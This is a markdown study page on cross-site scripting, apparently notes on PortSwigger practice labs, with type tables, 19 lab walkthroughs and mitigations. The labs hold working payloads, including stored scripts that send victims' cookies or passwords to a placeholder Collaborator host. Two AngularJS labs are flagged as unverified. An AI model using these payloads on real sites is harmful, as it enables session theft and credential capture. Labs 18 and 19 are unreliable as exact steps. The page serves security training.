[Home](../README.md) / [Web security](README.md) / Browser attacks

# Cross-site scripting (XSS)

| Reference | Details |
|---|---|
| **Summary** | Attacker-controlled JavaScript runs in a victim's browser within the application's origin. |
| **Impact** | Session theft, credential capture and actions performed as the victim. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-79](https://cwe.mitre.org/data/definitions/79.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | Search, comments, profile fields, URL parameters, file names, error pages |
| **Tools** | Burp Suite, XSS cheat sheet |
| **Remediation** | Encode output by context and apply a strict Content Security Policy. |
| **Practice** | 19 step-by-step labs |

**On this page:** [Description](#description) · [Types of XSS](#types-of-xss) · [Impact](#impact) · [Labs: exploiting XSS](#labs-exploiting-xss) · [Labs: between HTML tags](#labs-between-html-tags) · [Labs: inside HTML attributes](#labs-inside-html-attributes) · [Labs: inside JavaScript](#labs-inside-javascript) · [Labs: AngularJS sandbox escapes](#labs-angularjs-sandbox-escapes) · [Mitigation](#mitigation)

## Description

An attacker gets their own JavaScript into a web page. The victim's browser runs it as if it came from the site.

## Types of XSS

| Type | Where the script comes from | Path |
|---|---|---|
| Stored | Saved on the server, for example in a comment | Every visitor to the page runs it |
| Reflected | Sent in a request and returned straight away | Request → server → response → browser runs it |
| DOM-based | Handled by unsafe JavaScript in the browser | Request → JavaScript reads input → unsafe output → browser runs it |

### Reflected and DOM-based compared

| | Reflected XSS | DOM-based XSS |
|---|---|---|
| Where it happens | On the server | In the browser |
| Payload in the HTML response | Yes | Usually not |
| Seen by server logs or a WAF | Yes | Often not, for example after `#` in a URL |
| Common sources | Request parameters | `location.search`, `location.hash` |
| Detection | Easier | Harder |

DOM-based XSS has its own page: [DOM-based XSS](20-dom-based-xss.md).

## Impact

- Stolen data
- Actions performed as the victim
- Account takeover
- Control of the victim's browser session on that site
- Malware delivery
- Defaced pages
- Social engineering
- Redirects to other sites

## Labs: exploiting XSS

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Steal cookies</b></summary>

**Goal:** Take over the session of someone who reads the comments.

**Method:** A stored script sends each visitor's session cookie to the attacker.

**Steps**

1. Post a comment with this payload:

```html
<script>
fetch('https://YOUR-COLLABORATOR', {method: 'POST', mode: 'no-cors', body: document.cookie});
</script>
```

2. Poll **Collaborator** and copy the victim's session cookie.
3. Reload the home page, intercept the request and replace your cookie with the stolen one.

**When it doesn't work:** the victim may be logged out, the cookie may be `HttpOnly`, or the session may be tied to an IP address or already expired.

</details>

<details>
<summary><b>Lab 2: Capture passwords</b></summary>

**Goal:** Collect a username and password.

**Method:** Injected login fields are completed by the victim's password manager, and the script captures the values.

**Steps**

1. Post this comment:

```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://YOUR-COLLABORATOR',{method:'POST',mode:'no-cors',body:username.value+':'+this.value});">
```

2. Poll **Collaborator** for the login details.
3. Log in as the victim.

</details>

<details>
<summary><b>Lab 3: Use XSS to bypass CSRF protection</b></summary>

**Goal:** Change the email address of everyone who reads your comment.

**Method:** The script runs in the application's origin, so it can read the CSRF token and submit the form.

**Steps**

1. Log in and confirm that the email form uses a CSRF token.
2. Post this comment:

```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var changeReq = new XMLHttpRequest();
  changeReq.open('post', '/my-account/change-email', true);
  changeReq.send('csrf='+token+'&email=test@test.com');
}
</script>
```

3. Each reader's address changes. An attacker could now request a password reset.

</details>

## Labs: between HTML tags

The right payload depends on two things: **where** your text lands in the page, and **what the site does to it** first. So always search for a harmless word and look where it appears.

<details>
<summary><b>Lab 4: Nothing is encoded</b></summary>

**Goal:** Show an alert.

**Method:** Input is reflected between HTML tags without encoding.

**Steps**

1. **Reflected version:** put this in the search box. **Stored version:** put it in a comment.

```html
<script>alert(1)</script>
```

2. The alert appears. For the stored version, open the blog post again.

If `script` is blocked, try `<img src=1 onerror=alert(1)>`.

</details>

<details>
<summary><b>Lab 5: Most tags and attributes blocked</b></summary>

**Goal:** Call `print()` in the victim's browser.

**Method:** Intruder identifies the tags and events that the filter does not block.

**Steps**

1. Search for `<img src=1 onerror=print()>` and see that it is blocked.
2. Send the request to Intruder and set the search value to `<§§>`.
3. Paste the tag list from the [XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet). `body` returns 200.
4. Change the value to `<body%20§§=1>` and paste the event list. `onresize` returns 200.
5. Put this on the exploit server and deliver it. Changing the frame's width triggers the event:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

</details>

<details>
<summary><b>Lab 6: Only custom tags allowed</b></summary>

**Goal:** Show the victim's cookie in an alert.

**Method:** Custom elements support events. The `#x` fragment focuses the element and triggers the script.

**Steps**

1. This is the tag:

```html
<xss id=x onfocus=alert(document.cookie) tabindex=1>
```

2. Put it in a link on the exploit server and deliver it:

```html
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29%20tabindex=1%3E#x';
</script>
```

</details>

<details>
<summary><b>Lab 7: Event handlers and href blocked</b></summary>

**Goal:** Make a link that runs a script when clicked.

**Method:** An SVG animation sets the link address, which avoids the blocked `href` attribute.

**Steps**

1. Use Intruder to find the allowed tags.
2. Take this payload. The words "Click me" invite the user to click:

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a></svg>
```

3. URL-encode it and place it in the `search` parameter.

</details>

<details>
<summary><b>Lab 8: Some SVG tags allowed</b></summary>

**Goal:** Show an alert.

**Method:** The filter does not block one SVG animation event.

**Steps**

1. Test tags with Intruder. `<svg>`, `<animatetransform>`, `<title>` and `<image>` return 200.
2. Test events with `<svg><animatetransform%20§§=1>`. Only `onbegin` returns 200.
3. Open:

```text
https://YOUR-LAB-ID.web-security-academy.net/?search="><svg><animatetransform onbegin=alert(1)>
```

</details>

## Labs: inside HTML attributes

If nothing is encoded, close the attribute and the tag: `"><script>alert(document.domain)</script>`

<details>
<summary><b>Lab 9: Angle brackets encoded in an attribute</b></summary>

**Goal:** Show an alert without using `<` or `>`.

**Method:** Angle brackets are encoded, but an event attribute can be added to the existing tag.

**Steps**

1. Search for a word and find it inside double quotes in the response.
2. Search for:

```html
"onmouseover="alert(1)
```

3. Move the mouse over the search box.

**Another way:** `" autofocus onfocus=alert(document.domain) x="` needs no mouse. The final `x="` repairs the remaining HTML.

</details>

<details>
<summary><b>Lab 10: Stored XSS in a link</b></summary>

**Goal:** Run a script when someone clicks your name.

**Method:** The **Website** field is placed in a link, which accepts the `javascript:` scheme.

**Steps**

1. Post a comment and see that the website is used in `href`.
2. Post another with `javascript:alert(1)` as the website.
3. Click your name above the comment.

</details>

<details>
<summary><b>Lab 11: Canonical link tag</b></summary>

**Goal:** Run a script from an invisible tag.

**Method:** The URL is reflected in the canonical link element, where an access key and event can be added.

**Steps**

1. Open the page with:

```text
/?%27accesskey=%27x%27onclick=%27alert(1)
```

2. Press the shortcut:
   - Windows: `Alt+Shift+X`
   - macOS: `Ctrl+Alt+X`
   - Linux: `Alt+X`

</details>

<details>
<summary><b>Lab 12: Event with encoded characters</b></summary>

**Goal:** Run a script when someone clicks your name.

**Method:** The browser decodes HTML entities in `onclick` before it runs the script, so an encoded quote bypasses the filter.

**Steps**

1. Post a comment with a website address and find it inside `onclick`.
2. Post another with this website:

```text
http://foo?&apos;-alert(1)-&apos;
```

3. Click your name.

</details>

## Labs: inside JavaScript

<details>
<summary><b>Lab 13: Close the script block</b></summary>

**Goal:** Show an alert when quotes are escaped.

**Method:** The browser parses HTML before JavaScript, so `</script>` ends the script block even inside a string.

**Steps**

1. Search for a word and confirm that it appears inside a `<script>` block.
2. Send `test'payload`. The quote gets a backslash.
3. Send:

```html
</script><script>alert(1)</script>
```

</details>

<details>
<summary><b>Lab 14: Break out of a string</b></summary>

**Goal:** Show an alert when angle brackets are encoded.

**Method:** The payload closes the string, runs its code and keeps the remaining syntax valid.

**Steps**

1. Confirm that your word appears inside a quoted JavaScript string.
2. Send:

```javascript
'-alert(1)-'
```

**Other forms:** `';alert(1)//` and `'+alert(1)+'`

</details>

<details>
<summary><b>Lab 15: Quotes escaped, backslash not escaped</b></summary>

**Goal:** Show an alert although quotes are protected.

**Method:** A supplied backslash neutralizes the backslash added by the application.

**Steps**

1. Send `test'payload`. The quote becomes `\'`.
2. Send `test\payload`. The backslash is unchanged.
3. Send:

```javascript
\'-alert(1)//
```

</details>

<details>
<summary><b>Lab 16: Some characters blocked</b></summary>

**Goal:** Show an alert containing `1337`.

**Method:** `throw` passes a value to an error handler without parentheses, as in `onerror=alert;throw 1`.

**Steps**

1. Open:

```text
https://YOUR-LAB-ID.web-security-academy.net/post?postId=5&'},x=x=%3E{throw/**/onerror=alert,1337},toString=x,window%2b%27%27,{x:%27
```

2. Click **Back to blog**.

**What each part does**

- An arrow function holds the `throw`, and an empty comment replaces the blocked space.
- The function is assigned to `toString` on `window`.
- Turning `window` into text runs it.

More: [XSS without parentheses](https://portswigger.net/research/xss-without-parentheses-and-semi-colons).

</details>

<details>
<summary><b>Lab 17: Template literal</b></summary>

**Goal:** Show an alert when quotes and brackets are all encoded.

**Method:** Template literals evaluate expressions in `${...}`.

**Steps**

1. Confirm that your word appears between backticks.
2. Search for:

```javascript
${alert(1)}
```

</details>

## Labs: AngularJS sandbox escapes

Some old AngularJS versions tried to keep template code in a "sandbox". For the simple case without one, see [DOM-based XSS](20-dom-based-xss.md).

<details>
<summary><b>Lab 18: Sandbox escape without strings</b></summary>

**Goal:** Show an alert without quotes.

**Method:** The payload overrides an AngularJS string check, then builds `x=alert(1)` from character codes.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Open:

```text
https://YOUR-LAB-ID.web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

2. The numbers spell `x=alert(1)`, and the `orderBy` filter runs it.

</details>

<details>
<summary><b>Lab 19: Sandbox escape and CSP</b></summary>

**Goal:** Show the victim's cookie although CSP is active.

**Method:** AngularJS processes its own events, such as `ng-focus`, which CSP does not treat as inline scripts.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Put this on the exploit server and deliver it:

```html
<script>
location='https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27%3E#x';
</script>
```

2. `#x` focuses the field, and `orderBy` finds the window object and calls `alert`.

</details>

## Mitigation

- Encode output before displaying it.
- Validate input against allowed values.
- Avoid unsafe functions: `innerHTML`, `document.write` and `eval`.
- Use safe ones, such as `textContent`.
- Do not trust `location` or `document.referrer`.
- Use templates that escape automatically.
- Add a [Content Security Policy](21-content-security-policy.md).
- Set `HttpOnly` and `Secure` on cookies.
- Sanitize input on both the server and the client.
- Avoid inline JavaScript.

---

Previous: [DDL hijacking](18-ddl-hijacking.md) | Next: [DOM-based XSS](20-dom-based-xss.md)
